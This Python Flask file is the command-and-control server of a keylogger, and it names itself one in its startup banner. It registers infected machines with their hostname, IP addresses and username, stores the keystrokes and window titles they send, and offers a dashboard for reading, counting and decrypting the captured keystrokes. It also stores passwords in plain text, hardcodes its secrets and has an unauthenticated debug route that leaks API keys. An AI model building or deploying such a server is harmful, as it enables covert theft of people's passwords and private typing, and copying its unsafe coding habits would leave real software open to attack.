import pkgutil
import sys

# Fix for Python 3.14 compatibility
if not hasattr(pkgutil, 'get_loader'):
    pkgutil.get_loader = lambda name: __import__(name).__loader__

from flask import Flask, request, jsonify
from flask_cors import CORS
from flask_jwt_extended import JWTManager, create_access_token, jwt_required, get_jwt_identity
from flask_sqlalchemy import SQLAlchemy
from datetime import datetime, timedelta
import os
import uuid

# Initialize Flask
app = Flask(__name__)

# Configuration
app.config['SECRET_KEY'] = 'your-secret-key-change-this'
app.config['JWT_SECRET_KEY'] = 'jwt-secret-key-change-this'
app.config['JWT_ACCESS_TOKEN_EXPIRES'] = timedelta(hours=1)
app.config['SQLALCHEMY_DATABASE_URI'] = f'sqlite:///{os.path.join(os.path.dirname(__file__), "keylogger.db")}'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False

# Initialize extensions
CORS(app, origins=['http://localhost:3000', 'http://localhost:3001'])
jwt = JWTManager(app)
db = SQLAlchemy(app)

# Database Models
class User(db.Model):
    __tablename__ = 'users'
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(80), unique=True, nullable=False)
    password = db.Column(db.String(200), nullable=False)
    api_key = db.Column(db.String(64), unique=True)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

class Client(db.Model):
    __tablename__ = 'clients'
    id = db.Column(db.Integer, primary_key=True)
    client_id = db.Column(db.String(100), unique=True, nullable=False)
    hostname = db.Column(db.String(100))
    os_version = db.Column(db.String(200))
    public_ip = db.Column(db.String(50))
    private_ip = db.Column(db.String(50))
    username = db.Column(db.String(100))
    last_seen = db.Column(db.DateTime, default=datetime.utcnow)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

class Keystroke(db.Model):
    __tablename__ = 'keystrokes'
    id = db.Column(db.Integer, primary_key=True)
    client_id = db.Column(db.String(100), nullable=False)
    keystrokes = db.Column(db.Text, nullable=False)
    window_title = db.Column(db.String(200))
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

# Create tables
with app.app_context():
    db.create_all()
    print("Database tables created!")

# Helper function to verify API key
def verify_api_key(api_key):
    return User.query.filter_by(api_key=api_key).first()

# Routes
@app.route('/api/health', methods=['GET'])
def health():
    return jsonify({'status': 'healthy', 'timestamp': datetime.now().isoformat()})

@app.route('/api/auth/register', methods=['POST'])
def register():
    data = request.get_json()
    username = data.get('username')
    password = data.get('password')
    
    if User.query.filter_by(username=username).first():
        return jsonify({'error': 'Username exists'}), 400
    
    api_key = str(uuid.uuid4()).replace('-', '')[:32]
    
    user = User(
        username=username,
        password=password,
        api_key=api_key
    )
    
    db.session.add(user)
    db.session.commit()
    
    return jsonify({
        'message': 'User created',
        'api_key': api_key,
        'username': username
    })

@app.route('/api/auth/login', methods=['POST'])
def login():
    data = request.get_json()
    username = data.get('username')
    password = data.get('password')
    
    user = User.query.filter_by(username=username, password=password).first()
    
    if not user:
        return jsonify({'error': 'Invalid credentials'}), 401
    
    access_token = create_access_token(identity=username)
    return jsonify({'token': access_token, 'username': username})

@app.route('/api/client/register', methods=['POST'])
def register_client():
    api_key = request.headers.get('X-API-Key')
    print(f"[DEBUG] Register - API Key: {api_key}")
    
    if not api_key or not verify_api_key(api_key):
        print("[DEBUG] Register - Invalid API key")
        return jsonify({'error': 'Invalid API key'}), 401
    
    data = request.get_json()
    client_id = data.get('client_id')
    print(f"[DEBUG] Register - Client ID: {client_id}")
    
    client = Client.query.filter_by(client_id=client_id).first()
    
    if client:
        client.hostname = data.get('hostname')
        client.os_version = data.get('os_version')
        client.public_ip = data.get('public_ip')
        client.private_ip = data.get('private_ip')
        client.username = data.get('username')
        client.last_seen = datetime.utcnow()
    else:
        client = Client(
            client_id=client_id,
            hostname=data.get('hostname'),
            os_version=data.get('os_version'),
            public_ip=data.get('public_ip'),
            private_ip=data.get('private_ip'),
            username=data.get('username')
        )
        db.session.add(client)
    
    db.session.commit()
    print(f"[DEBUG] Register - Success for {client_id}")
    return jsonify({'status': 'registered', 'client_id': client_id})

@app.route('/api/client/keystrokes', methods=['POST'])
def receive_keystrokes():
    api_key = request.headers.get('X-API-Key')
    print(f"[DEBUG] Keystroke - API Key received: {api_key}")
    
    if not api_key or not verify_api_key(api_key):
        print("[DEBUG] Keystroke - Invalid API key")
        return jsonify({'error': 'Invalid API key'}), 401
    
    data = request.get_json()
    print(f"[DEBUG] Keystroke - Data received: {data}")
    
    try:
        keystroke = Keystroke(
            client_id=data.get('client_id'),
            keystrokes=data.get('keystrokes'),
            window_title=data.get('window_title', 'Unknown'),
            timestamp=datetime.fromisoformat(data.get('timestamp')) if data.get('timestamp') else datetime.utcnow()
        )
        
        db.session.add(keystroke)
        db.session.commit()
        print(f"[DEBUG] Keystroke - ✓ Saved keystroke with ID: {keystroke.id}")
        
        # Update client last seen
        Client.query.filter_by(client_id=data.get('client_id')).update(
            {'last_seen': datetime.utcnow()}
        )
        db.session.commit()
        
    except Exception as e:
        print(f"[DEBUG] Keystroke - ✗ Error saving: {e}")
        db.session.rollback()
        return jsonify({'error': str(e)}), 500
    
    return jsonify({'status': 'received', 'id': keystroke.id})

@app.route('/api/dashboard/clients', methods=['GET'])
@jwt_required()
def get_clients():
    clients = Client.query.order_by(Client.last_seen.desc()).all()
    return jsonify([{
        'client_id': c.client_id,
        'hostname': c.hostname,
        'os_version': c.os_version,
        'public_ip': c.public_ip,
        'private_ip': c.private_ip,
        'username': c.username,
        'last_seen': c.last_seen.isoformat()
    } for c in clients])

@app.route('/api/dashboard/keystrokes/<client_id>', methods=['GET'])
@jwt_required()
def get_keystrokes(client_id):
    limit = request.args.get('limit', 100, type=int)
    keystrokes = Keystroke.query.filter_by(client_id=client_id)\
        .order_by(Keystroke.timestamp.desc())\
        .limit(limit).all()
    
    return jsonify([{
        'id': k.id,
        'keystrokes': k.keystrokes,
        'window_title': k.window_title,
        'timestamp': k.timestamp.isoformat()
    } for k in keystrokes])

@app.route('/api/dashboard/analytics/<client_id>', methods=['GET'])
@jwt_required()
def get_analytics(client_id):
    from sqlalchemy import func
    
    daily = db.session.query(
        func.date(Keystroke.timestamp).label('date'),
        func.count().label('count')
    ).filter(Keystroke.client_id == client_id)\
     .group_by(func.date(Keystroke.timestamp))\
     .all()
    
    total = Keystroke.query.filter_by(client_id=client_id).count()
    
    return jsonify({
        'daily_activity': [{'date': d[0], 'count': d[1]} for d in daily],
        'total_logs': total
    })

@app.route('/api/debug/users', methods=['GET'])
def debug_users():
    users = User.query.all()
    return jsonify([{'username': u.username, 'api_key': u.api_key} for u in users])

@app.route('/api/dashboard/decrypt', methods=['POST'])
@jwt_required()
def decrypt_keystrokes():
    """Decrypt keystrokes for display in dashboard"""
    from cryptography.fernet import Fernet
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
    import base64
    import json
    
    data = request.get_json()
    keystrokes = data.get('keystrokes', [])
    
    # Same encryption settings as client
    SALT = b'salt_123456789012'
    PASSWORD = b'your-secure-password'
    
    def get_encryption_key():
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=SALT,
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(PASSWORD))
        return key
    
    decrypted_logs = []
    
    for log in keystrokes:
        try:
            encrypted_hex = log.get('keystrokes', '')
            if encrypted_hex and not encrypted_hex.startswith('['):
                # It's encrypted, try to decrypt
                key = get_encryption_key()
                f = Fernet(key)
                encrypted_bytes = bytes.fromhex(encrypted_hex)
                decrypted = f.decrypt(encrypted_bytes)
                decrypted_data = json.loads(decrypted.decode())
                
                # Format for display
                if isinstance(decrypted_data, list):
                    for item in decrypted_data:
                        decrypted_logs.append({
                            'timestamp': log.get('timestamp'),
                            'window_title': log.get('window_title'),
                            'keystrokes': item.get('key', ''),
                            'decrypted': True
                        })
                else:
                    decrypted_logs.append({
                        'timestamp': log.get('timestamp'),
                        'window_title': log.get('window_title'),
                        'keystrokes': str(decrypted_data),
                        'decrypted': True
                    })
            else:
                # Already plain text
                decrypted_logs.append({
                    'timestamp': log.get('timestamp'),
                    'window_title': log.get('window_title'),
                    'keystrokes': log.get('keystrokes', ''),
                    'decrypted': False
                })
        except Exception as e:
            print(f"Decryption error: {e}")
            decrypted_logs.append({
                'timestamp': log.get('timestamp'),
                'window_title': log.get('window_title'),
                'keystrokes': f'[DECRYPT FAILED: {e}]',
                'decrypted': False
            })
    
    return jsonify({'decrypted': decrypted_logs})

if __name__ == '__main__':
    print("\n" + "="*50)
    print("KEYLOGGER SERVER STARTING")
    print("="*50)
    print("Server URL: http://localhost:5000")
    print("Dashboard URL: http://localhost:3000")
    print("\nTo create a user, run in another terminal:")
    print('curl -X POST http://localhost:5000/api/auth/register -H "Content-Type: application/json" -d "{\\"username\\":\\"admin\\",\\"password\\":\\"admin123\\"}"')
    print("\nTo test server health:")
    print("curl http://localhost:5000/api/health")
    print("="*50 + "\n")
    
    app.run(host='0.0.0.0', port=5000, debug=True)